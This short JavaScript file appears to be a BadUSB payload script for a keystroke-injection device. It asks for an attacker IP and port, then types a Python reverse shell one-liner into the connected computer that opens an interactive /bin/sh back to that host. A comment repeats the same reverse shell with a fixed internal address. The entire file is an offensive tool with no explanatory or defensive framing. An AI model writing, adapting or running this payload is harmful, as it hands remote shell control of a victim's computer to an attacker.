var dialog = require("dialog");
var badusb = require("badusb");

var ip = dialog.prompt("",15,"IP:")
var port = dialog.prompt("",5,"Port:");
if (ip && port) {
    dialog.info("Connecting to " + ip + ":" + port);
    console.log("Connecting to " + ip + ":" + port);
}

//Python reverse shell command
//python -c 'import socket,subprocess,os;ip="10.0.0.25";port=8080;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((ip,port));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
var cmd = "python -c 'import socket,subprocess,os;ip=\"" + ip + "\";port=" + port + ";s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((ip,port));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'";

if (badusb.setup()) {
    badusb.println(cmd);
    console.log("BadUSB mode enabled");
} else {
    dialog.info("BadUSB not available");
    console.log("BadUSB not available");
}